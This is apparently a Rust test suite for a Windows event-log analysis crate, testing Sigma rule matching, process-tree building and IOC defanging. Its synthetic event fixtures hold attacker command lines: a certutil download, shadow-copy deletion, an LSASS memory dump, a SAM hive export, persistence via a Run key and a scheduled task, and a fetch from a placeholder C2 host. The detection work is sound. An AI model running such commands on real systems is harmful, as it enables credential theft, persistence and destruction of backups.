use evtx_core::analysis::{
    build_process_tree, extract_iocs_from_events, query_events, query_events_with_severity,
    summarize_events,
};
use evtx_core::discover_evtx_files;
use evtx_core::model::{EventRecord, PresetFilter, Severity};
use evtx_core::reader::normalize_event_json;
use evtx_core::sigma::{load_sigma_rules_dir, parse_sigma_yaml, run_sigma_rules};
use serde_json::json;
use std::collections::{BTreeMap, BTreeSet};
use std::fs;
use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

fn manual_event(
    record_id: u64,
    event_id: u32,
    level: Severity,
    data: &[(&str, &str)],
) -> EventRecord {
    let event_data: BTreeMap<String, String> = data
        .iter()
        .map(|(k, v)| ((*k).to_string(), (*v).to_string()))
        .collect();
    let user = data
        .iter()
        .find(|(k, _)| k.eq_ignore_ascii_case("User"))
        .map(|(_, v)| (*v).to_string())
        .unwrap_or_default();
    EventRecord {
        record_id,
        timestamp: format!("2026-12-20T09:00:{record_id:02}Z"),
        event_id,
        level,
        channel: "Test".to_string(),
        provider: "TestProvider".to_string(),
        computer: "HOST".to_string(),
        user,
        summary: format!("event {event_id}"),
        event_data,
    }
}

#[test]
fn normalizes_events_builds_process_tree_matches_sigma_and_defangs_iocs() {
    let parent_json = json!({
        "Event": {
            "System": {
                "Provider": { "#attributes": { "Name": "Microsoft-Windows-Sysmon" } },
                "EventID": 1,
                "Level": 4,
                "TimeCreated": { "#attributes": { "SystemTime": "2026-12-20T09:00:00Z" } },
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "WKSTN-01"
            },
            "EventData": {
                "ProcessGuid": "{A1}",
                "ParentProcessGuid": "{ROOT}",
                "ProcessId": "1000",
                "ParentProcessId": "400",
                "Image": "C:\\Windows\\System32\\cmd.exe",
                "CommandLine": "cmd.exe /c start",
                "User": "CORP\\alice"
            }
        }
    });

    let child_json = json!({
        "Event": {
            "System": {
                "Provider": { "#attributes": { "Name": "Microsoft-Windows-Sysmon" } },
                "EventID": 1,
                "Level": 2,
                "TimeCreated": { "#attributes": { "SystemTime": "2026-12-20T09:00:05Z" } },
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "WKSTN-01"
            },
            "EventData": {
                "ProcessGuid": "{B2}",
                "ParentProcessGuid": "{A1}",
                "ProcessId": "2044",
                "ParentProcessId": "1000",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": "powershell.exe -EncodedCommand SQBFAFgA 203.0.113.55",
                "User": "CORP\\alice"
            }
        }
    });

    let dns_json = json!({
        "Event": {
            "System": {
                "Provider": { "#attributes": { "Name": "Microsoft-Windows-Sysmon" } },
                "EventID": 22,
                "Level": 4,
                "TimeCreated": { "#attributes": { "SystemTime": "2026-12-20T09:00:08Z" } },
                "Channel": "Microsoft-Windows-Sysmon/Operational",
                "Computer": "WKSTN-01"
            },
            "EventData": {
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "QueryName": "stage2.example.invalid"
            }
        }
    });

    let events = vec![
        normalize_event_json(1, "", &parent_json),
        normalize_event_json(2, "", &child_json),
        normalize_event_json(3, "", &dns_json),
    ];

    // 1. Summary & Preset filtering
    let sum = summarize_events("test.evtx", &events, 12);
    assert_eq!(sum.total_events, 3);
    assert_eq!(
        query_events(&events, PresetFilter::SysmonCore, None, None, true).len(),
        3
    );
    assert_eq!(
        query_events(&events, PresetFilter::HighSeverity, None, None, true).len(),
        1
    );

    // 2. Process tree links child {B2} under parent {A1}
    let tree = build_process_tree(&events);
    assert_eq!(tree.len(), 1);
    assert_eq!(tree[0].process_key, "{A1}");
    assert_eq!(tree[0].children.len(), 1);
    assert_eq!(tree[0].children[0].process_key, "{B2}");

    // 3. Sigma YAML rule detection
    let rule = parse_sigma_yaml(
        r#"
title: Encoded PowerShell
id: rule-001
level: high
detection:
  selection:
    Image|endswith: '\powershell.exe'
    CommandLine|contains: '-EncodedCommand'
  condition: selection
"#,
    )
    .unwrap();
    let hits = run_sigma_rules(&events, &[rule]);
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].record_id, 2);

    // 4. IOC extraction & defanging
    let iocs = extract_iocs_from_events(&events, true);
    assert!(iocs.ipv4.contains(&"203[.]0[.]113[.]55".to_string()));
    assert!(iocs
        .domains
        .contains(&"stage2[.]example[.]invalid".to_string()));
}

#[test]
fn presets_filters_and_text_queries_work_together() {
    let events = vec![
        manual_event(
            1,
            4688,
            Severity::Info,
            &[("User", "alice"), ("CommandLine", "powershell.exe -NoP")],
        ),
        manual_event(
            2,
            4625,
            Severity::Warning,
            &[("User", "bob"), ("IpAddress", "203.0.113.55")],
        ),
        manual_event(3, 4720, Severity::Error, &[("TargetUserName", "mallory")]),
        manual_event(4, 1102, Severity::Critical, &[("SubjectUserName", "admin")]),
        manual_event(
            5,
            3,
            Severity::Info,
            &[("User", "alice"), ("DestinationIp", "203.0.113.55")],
        ),
    ];

    let process = query_events(&events, PresetFilter::ProcessCreation, None, None, true);
    assert_eq!(process.len(), 1);
    assert_eq!(process[0].event_id, 4688);

    let logons = query_events(&events, PresetFilter::Logons, None, None, true);
    assert_eq!(logons.len(), 1);
    assert_eq!(logons[0].event_id, 4625);

    let persistence = query_events(&events, PresetFilter::Persistence, None, None, true);
    assert_eq!(persistence.len(), 2);
    assert_eq!(
        persistence[0].event_id, 1102,
        "critical events sort before errors"
    );
    assert_eq!(persistence[1].event_id, 4720);

    let high = query_events(&events, PresetFilter::HighSeverity, None, None, true);
    assert_eq!(high.len(), 2);
    assert_eq!(high[0].level, Severity::Critical);

    let text = query_events(&events, PresetFilter::All, None, Some("POWERSHELL"), true);
    assert_eq!(text.len(), 1);
    assert_eq!(text[0].event_id, 4688);

    let text_ip = query_events(
        &events,
        PresetFilter::All,
        Some(3),
        Some("203.0.113.55"),
        true,
    );
    assert_eq!(text_ip.len(), 1);
    assert_eq!(text_ip[0].event_id, 3);

    assert!(PresetFilter::from_name("sysmon").is_some());
    assert!(PresetFilter::from_name("not-a-preset").is_none());

    let summary = summarize_events("synthetic.evtx", &events, 1);
    assert_eq!(summary.total_events, 5);
    assert_eq!(summary.time_start, "2026-12-20T09:00:01Z");
    assert_eq!(summary.time_end, "2026-12-20T09:00:05Z");
    assert_eq!(summary.severity_counts.get("CRITICAL"), Some(&1));
    assert_eq!(summary.severity_counts.get("INFO"), Some(&2));
}

#[test]
fn sigma_supports_all_modifier_and_filters() {
    let base = manual_event(
        1,
        1,
        Severity::Info,
        &[
            (
                "Image",
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            ),
            ("CommandLine", "powershell.exe -NoP -enc SQBFAFgA"),
            ("User", "CORP\\alice"),
        ],
    );
    let filtered_user = manual_event(
        2,
        1,
        Severity::Info,
        &[
            (
                "Image",
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            ),
            ("CommandLine", "powershell.exe -NoP -enc SQBFAFgA"),
            ("User", "CORP\\svc_backup"),
        ],
    );
    let missing_all_pattern = manual_event(
        3,
        1,
        Severity::Info,
        &[
            (
                "Image",
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            ),
            ("CommandLine", "powershell.exe -enc SQBFAFgA"),
            ("User", "CORP\\alice"),
        ],
    );

    let rule = parse_sigma_yaml(
        r#"
title: Hidden Encoded PowerShell
id: rule-002
level: high
detection:
  selection:
    Image|endswith:
      - '\powershell.exe'
      - '\pwsh.exe'
    CommandLine|contains|all:
      - '-enc'
      - '-NoP'
  filter_service_account:
    User|contains: 'svc_'
  condition: selection and not filter
"#,
    )
    .unwrap();

    assert_eq!(rule.level, "HIGH");
    assert_eq!(rule.selections.len(), 2);
    let hits = run_sigma_rules(&[base, filtered_user, missing_all_pattern], &[rule]);
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].record_id, 1);
    assert_eq!(hits[0].rule_id, "rule-002");

    let channel_rule = parse_sigma_yaml(
        r#"
title: Channel Match
detection:
  selection:
    Channel: 'Test'
    Provider_Name|startswith: 'Test'
  condition: selection
"#,
    )
    .unwrap();
    assert_eq!(channel_rule.level, "MEDIUM");
    assert_eq!(channel_rule.id, "Channel Match");
    assert_eq!(
        run_sigma_rules(&[manual_event(9, 99, Severity::Info, &[])], &[channel_rule]).len(),
        1
    );
}

#[test]
fn process_tree_links_security_4688_and_keeps_orphans_as_roots() {
    let parent = manual_event(
        1,
        4688,
        Severity::Info,
        &[
            ("NewProcessId", "0x100"),
            ("NewProcessName", "C:\\Windows\\System32\\cmd.exe"),
            ("ProcessId", "0x50"),
            ("CommandLine", "cmd.exe /c powershell.exe"),
            ("User", "CORP\\alice"),
        ],
    );
    let child = manual_event(
        2,
        4688,
        Severity::Info,
        &[
            ("NewProcessId", "0x200"),
            (
                "NewProcessName",
                "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            ),
            ("ProcessId", "0x100"),
            ("CommandLine", "powershell.exe -NoP"),
            ("User", "CORP\\alice"),
        ],
    );
    let orphan = manual_event(
        3,
        4688,
        Severity::Info,
        &[
            ("NewProcessId", "0x300"),
            ("NewProcessName", "C:\\Windows\\System32\\whoami.exe"),
            ("ProcessId", "0x999"),
            ("CommandLine", "whoami"),
            ("User", "CORP\\bob"),
        ],
    );

    let tree = build_process_tree(&[parent, child, orphan]);
    assert_eq!(tree.len(), 2);
    assert_eq!(tree[0].process_key, "HOST:0x100");
    assert_eq!(tree[0].pid, "0x100");
    assert_eq!(tree[0].image, "C:\\Windows\\System32\\cmd.exe");
    assert_eq!(tree[0].children.len(), 1);
    assert_eq!(tree[0].children[0].process_key, "HOST:0x200");
    assert_eq!(tree[0].children[0].parent_key, "HOST:0x100");
    assert!(tree[0].children[0].image.ends_with("powershell.exe"));
    assert_eq!(tree[1].process_key, "HOST:0x300");
    assert!(tree[1].children.is_empty());
}

#[test]
fn ioc_extraction_filters_internal_ips_dedups_and_supports_raw_mode() {
    let sha_upper = "ABCDEF0123456789abcdef0123456789ABCDEF0123456789abcdef0123456789";
    let sha_lower = sha_upper.to_ascii_lowercase();
    let events = vec![
        manual_event(
            1,
            3,
            Severity::Info,
            &[
                (
                    "DestinationIp",
                    "8.8.8.8 10.0.0.5 172.20.1.1 192.168.1.10 127.0.0.1 169.254.1.2 224.0.0.1",
                ),
                (
                    "CommandLine",
                    "fetch http://c2.example.org/payload. from 203.0.113.9:443 and 8.8.8.8",
                ),
                ("DuplicateUrl", "http://c2.example.org/payload"),
                ("Hash", sha_upper),
            ],
        ),
        manual_event(
            2,
            22,
            Severity::Info,
            &[("QueryName", "Sub.Evil.Test"), ("Note", "not-a-domain")],
        ),
    ];

    let defanged = extract_iocs_from_events(&events, true);
    assert_eq!(defanged.ipv4, vec!["203[.]0[.]113[.]9", "8[.]8[.]8[.]8"]);
    assert_eq!(
        defanged.domains,
        vec!["c2[.]example[.]org", "sub[.]evil[.]test"]
    );
    assert_eq!(defanged.urls, vec!["hxxp://c2[.]example[.]org/payload"]);
    assert_eq!(defanged.sha256, vec![sha_lower.clone()]);
    assert_eq!(
        defanged.total,
        defanged.ipv4.len() + defanged.domains.len() + defanged.urls.len() + defanged.sha256.len()
    );

    let raw = extract_iocs_from_events(&events, false);
    assert_eq!(raw.ipv4, vec!["203.0.113.9", "8.8.8.8"]);
    assert_eq!(raw.domains, vec!["c2.example.org", "sub.evil.test"]);
    assert_eq!(raw.urls, vec!["http://c2.example.org/payload"]);
    assert_eq!(raw.sha256, vec![sha_lower]);
    assert_eq!(raw.total, 6);

    let https = manual_event(
        3,
        22,
        Severity::Info,
        &[("Url", "https://stage3.example.net/a")],
    );
    let https_iocs = extract_iocs_from_events(&[https], true);
    assert_eq!(https_iocs.urls, vec!["hxxps://stage3[.]example[.]net/a"]);
}

#[test]
fn discover_evtx_files_finds_nested_logs_and_skips_build_dirs() {
    let unique = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_nanos();
    let root =
        std::env::temp_dir().join(format!("evtxlens-discover-{}-{unique}", std::process::id()));
    fs::create_dir_all(root.join("nested")).unwrap();
    fs::create_dir_all(root.join("target")).unwrap();
    fs::create_dir_all(root.join(".git")).unwrap();
    fs::create_dir_all(root.join("node_modules")).unwrap();
    fs::write(root.join("a.evtx"), b"x").unwrap();
    fs::write(root.join("nested").join("b.EVTX"), b"x").unwrap();
    fs::write(root.join("nested").join("notes.txt"), b"x").unwrap();
    fs::write(root.join("target").join("skip.evtx"), b"x").unwrap();
    fs::write(root.join(".git").join("skip.evtx"), b"x").unwrap();
    fs::write(root.join("node_modules").join("skip.evtx"), b"x").unwrap();

    let files = discover_evtx_files(&root);
    let names: Vec<String> = files
        .iter()
        .map(|p| {
            p.file_name()
                .unwrap()
                .to_string_lossy()
                .to_ascii_lowercase()
        })
        .collect();
    assert_eq!(names, vec!["a.evtx".to_string(), "b.evtx".to_string()]);
    assert!(discover_evtx_files(&root.join("missing")).is_empty());

    let _ = fs::remove_dir_all(&root);
}

fn bundled_rules_dir() -> std::path::PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules")
}

#[test]
fn bundled_sigma_rules_all_parse_with_zero_skipped() {
    let rules_dir = bundled_rules_dir();
    let disk_rule_files = fs::read_dir(&rules_dir)
        .unwrap()
        .filter_map(|entry| entry.ok())
        .filter(|entry| {
            entry
                .path()
                .extension()
                .and_then(|ext| ext.to_str())
                .is_some_and(|ext| matches!(ext, "yml" | "yaml"))
        })
        .count();

    let rules = load_sigma_rules_dir(&rules_dir).unwrap();
    assert!(
        disk_rule_files >= 13,
        "expected at least 13 bundled Sigma rules, found {disk_rule_files}"
    );
    assert_eq!(
        rules.len(),
        disk_rule_files,
        "every bundled YAML file must parse into a Sigma rule (zero skipped)"
    );

    let ids: BTreeSet<&str> = rules.iter().map(|rule| rule.id.as_str()).collect();
    assert_eq!(
        ids.len(),
        rules.len(),
        "bundled Sigma rule ids must be unique"
    );

    let expected_ids = [
        "6d1a4f02-2c31-4a7b-9e10-100000000001", // audit_log_cleared
        "6d1a4f02-2c31-4a7b-9e10-100000000002", // shadow_copy_deletion
        "6d1a4f02-2c31-4a7b-9e10-100000000003", // lolbin_download
        "6d1a4f02-2c31-4a7b-9e10-100000000004", // wmi_process_spawn
        "6d1a4f02-2c31-4a7b-9e10-100000000005", // new_service_installed
        "6d1a4f02-2c31-4a7b-9e10-100000000006", // scheduled_task_creation
        "6d1a4f02-2c31-4a7b-9e10-100000000007", // local_user_created
        "6d1a4f02-2c31-4a7b-9e10-100000000008", // run_key_modification
        "6d1a4f02-2c31-4a7b-9e10-100000000009", // lsass_dump_cmdline
        "6d1a4f02-2c31-4a7b-9e10-100000000010", // ntds_sam_dump
        "6d1a4f02-2c31-4a7b-9e10-100000000011", // rdp_failed_logon
        "6d1a4f02-2c31-4a7b-9e10-100000000012", // remote_service_exec
        "7f5d7ea5-0f2f-4d38-8f1a-6b2f1a9c0001", // wmic_remote_xsl
        "9b2f5a10-4c9d-4a8e-b3c1-77e810c21001", // suspicious_powershell
    ];
    for id in expected_ids {
        assert!(ids.contains(id), "missing bundled Sigma rule id {id}");
    }
}

#[test]
fn bundled_sigma_rules_match_representative_events() {
    let rules = load_sigma_rules_dir(&bundled_rules_dir()).unwrap();
    let events = vec![
        // 1: suspicious_powershell
        manual_event(
            1,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
                ("CommandLine", "powershell.exe -NoP -EncodedCommand SQBFAFgA"),
            ],
        ),
        // 2: wmic_remote_xsl
        manual_event(
            2,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\System32\\wbem\\WMIC.exe"),
                ("CommandLine", "wmic process list /format:\"https://example.invalid/a.xsl\""),
            ],
        ),
        // 3 and 4: audit_log_cleared (Security 1102 and System 104)
        manual_event(3, 1102, Severity::Critical, &[("SubjectUserName", "admin")]),
        manual_event(4, 104, Severity::Critical, &[("Provider", "EventLog")]),
        // 5: shadow_copy_deletion
        manual_event(
            5,
            1,
            Severity::Info,
            &[("CommandLine", "vssadmin.exe delete shadows /all /quiet")],
        ),
        // 6: lolbin_download
        manual_event(
            6,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\System32\\certutil.exe"),
                ("CommandLine", "certutil.exe -urlcache -split -f http://example.invalid/a.exe"),
            ],
        ),
        // 7: wmi_process_spawn
        manual_event(
            7,
            1,
            Severity::Info,
            &[
                ("ParentImage", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"),
                ("Image", "C:\\Windows\\System32\\cmd.exe"),
                ("CommandLine", "cmd.exe /c whoami"),
            ],
        ),
        // 8: new_service_installed
        manual_event(
            8,
            7045,
            Severity::Info,
            &[
                ("ServiceName", "UpdaterSvc"),
                ("ImagePath", "C:\\Users\\Public\\UpdaterSvc.exe"),
            ],
        ),
        // 9: scheduled_task_creation
        manual_event(
            9,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\System32\\schtasks.exe"),
                (
                    "CommandLine",
                    "schtasks.exe /create /tn Updater /tr \"powershell.exe -enc AAA\" /sc onlogon",
                ),
            ],
        ),
        // 10: local_user_created
        manual_event(10, 4720, Severity::Info, &[("TargetUserName", "backdoor")]),
        // 11: run_key_modification
        manual_event(
            11,
            13,
            Severity::Info,
            &[
                (
                    "TargetObject",
                    "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater",
                ),
                ("Details", "powershell.exe -w hidden -enc AAA"),
            ],
        ),
        // 12: lsass_dump_cmdline
        manual_event(
            12,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\System32\\rundll32.exe"),
                (
                    "CommandLine",
                    "rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\Temp\\lsass.dmp full",
                ),
            ],
        ),
        // 13: ntds_sam_dump
        manual_event(
            13,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\System32\\reg.exe"),
                ("CommandLine", "reg.exe save hklm\\sam C:\\Temp\\sam.hiv /y"),
            ],
        ),
        // 14: rdp_failed_logon (external address -> hit)
        manual_event(
            14,
            4625,
            Severity::Warning,
            &[
                ("LogonType", "10"),
                ("IpAddress", "203.0.113.5"),
                ("TargetUserName", "admin"),
            ],
        ),
        // 15: rdp_failed_logon loopback -> filtered, must not hit
        manual_event(
            15,
            4625,
            Severity::Warning,
            &[
                ("LogonType", "10"),
                ("IpAddress", "127.0.0.1"),
                ("TargetUserName", "admin"),
            ],
        ),
        // 16: remote_service_exec
        manual_event(
            16,
            1,
            Severity::Info,
            &[
                ("ParentImage", "C:\\Windows\\System32\\services.exe"),
                ("Image", "C:\\Windows\\System32\\cmd.exe"),
                ("CommandLine", "cmd.exe /c whoami"),
            ],
        ),
        // 17: benign PowerShell -> must not hit
        manual_event(
            17,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
                ("CommandLine", "powershell.exe Get-Date"),
            ],
        ),
    ];

    let hits = run_sigma_rules(&events, &rules);
    let got: BTreeSet<(u64, &str)> = hits
        .iter()
        .map(|hit| (hit.record_id, hit.rule_id.as_str()))
        .collect();
    let expected: BTreeSet<(u64, &str)> = BTreeSet::from([
        (1, "9b2f5a10-4c9d-4a8e-b3c1-77e810c21001"),
        (2, "7f5d7ea5-0f2f-4d38-8f1a-6b2f1a9c0001"),
        (3, "6d1a4f02-2c31-4a7b-9e10-100000000001"),
        (4, "6d1a4f02-2c31-4a7b-9e10-100000000001"),
        (5, "6d1a4f02-2c31-4a7b-9e10-100000000002"),
        (6, "6d1a4f02-2c31-4a7b-9e10-100000000003"),
        (7, "6d1a4f02-2c31-4a7b-9e10-100000000004"),
        (8, "6d1a4f02-2c31-4a7b-9e10-100000000005"),
        (9, "6d1a4f02-2c31-4a7b-9e10-100000000006"),
        (10, "6d1a4f02-2c31-4a7b-9e10-100000000007"),
        (11, "6d1a4f02-2c31-4a7b-9e10-100000000008"),
        (12, "6d1a4f02-2c31-4a7b-9e10-100000000009"),
        (13, "6d1a4f02-2c31-4a7b-9e10-100000000010"),
        (14, "6d1a4f02-2c31-4a7b-9e10-100000000011"),
        (16, "6d1a4f02-2c31-4a7b-9e10-100000000012"),
    ]);

    assert_eq!(
        got, expected,
        "bundled rules must hit only the intended events"
    );
    assert_eq!(hits.len(), expected.len());
    assert!(
        !hits.iter().any(|hit| hit.record_id == 15),
        "loopback filter failed"
    );
    assert!(
        !hits.iter().any(|hit| hit.record_id == 17),
        "benign PowerShell must not hit"
    );
}

#[test]
fn sigma_supports_regex_modifier_and_ignores_invalid_regex() {
    let valid_yaml = r#"
title: Encoded PowerShell Regex
id: re-test-001
level: high
detection:
  selection:
    CommandLine|re: 'powershell.*-enc\s+[a-z0-9+/=]{4,}'
  condition: selection
"#;
    let invalid_yaml = r#"
title: Malformed Regex Must Not Panic
id: re-test-002
level: medium
detection:
  selection:
    CommandLine|re: '(unclosed[regex'
  condition: selection
"#;
    let valid_rule = parse_sigma_yaml(valid_yaml).expect("parse valid regex rule");
    let invalid_rule = parse_sigma_yaml(invalid_yaml).expect("parse invalid regex rule");
    let events = vec![
        manual_event(
            1,
            1,
            Severity::Info,
            &[("CommandLine", "POWERSHELL.EXE -enc SQBFAFgA")],
        ),
        manual_event(
            2,
            1,
            Severity::Info,
            &[("CommandLine", "powershell Get-Date")],
        ),
    ];

    let hits = run_sigma_rules(&events, &[valid_rule, invalid_rule]);
    assert_eq!(hits.len(), 1);
    assert_eq!(hits[0].record_id, 1);
    assert_eq!(hits[0].rule_id, "re-test-001");
}

#[test]
fn sigma_supports_one_of_and_all_of_wildcard_conditions() {
    let one_of_yaml = r#"
title: One Of Selection Wildcard
id: wc-test-001
level: high
detection:
  selection_a:
    EventID: 4688
    CommandLine|contains: 'whoami'
  selection_b:
    EventID: 4688
    CommandLine|contains: 'nltest'
  condition: 1 of selection*
"#;
    let all_of_yaml = r#"
title: All Of Selection Wildcard
id: wc-test-002
level: high
detection:
  selection_img:
    Image|endswith: 'powershell.exe'
  selection_cmd:
    CommandLine|contains: '-enc'
  condition: all of selection*
"#;
    let one_rule = parse_sigma_yaml(one_of_yaml).expect("parse 1 of rule");
    let all_rule = parse_sigma_yaml(all_of_yaml).expect("parse all of rule");
    let events = vec![
        manual_event(
            1,
            4688,
            Severity::Info,
            &[("CommandLine", "nltest /dclist")],
        ),
        manual_event(2, 4688, Severity::Info, &[("CommandLine", "ipconfig /all")]),
        manual_event(
            3,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\powershell.exe"),
                ("CommandLine", "powershell.exe -enc AAAA"),
            ],
        ),
        manual_event(
            4,
            1,
            Severity::Info,
            &[
                ("Image", "C:\\Windows\\powershell.exe"),
                ("CommandLine", "powershell.exe Get-Help"),
            ],
        ),
    ];

    let one_hits = run_sigma_rules(&events, &[one_rule]);
    assert_eq!(one_hits.len(), 1);
    assert_eq!(one_hits[0].record_id, 1);

    let all_hits = run_sigma_rules(&events, &[all_rule]);
    assert_eq!(all_hits.len(), 1);
    assert_eq!(all_hits[0].record_id, 3);
}

#[test]
fn query_events_with_severity_enforces_threshold() {
    let events = vec![
        manual_event(1, 100, Severity::Critical, &[]),
        manual_event(2, 101, Severity::Error, &[]),
        manual_event(3, 102, Severity::Warning, &[]),
        manual_event(4, 103, Severity::Info, &[]),
    ];
    let high = query_events_with_severity(
        &events,
        PresetFilter::All,
        None,
        Some(Severity::Error),
        None,
        true,
    );
    let ids: Vec<u64> = high.iter().map(|e| e.record_id).collect();
    assert_eq!(ids, vec![1, 2]);
}
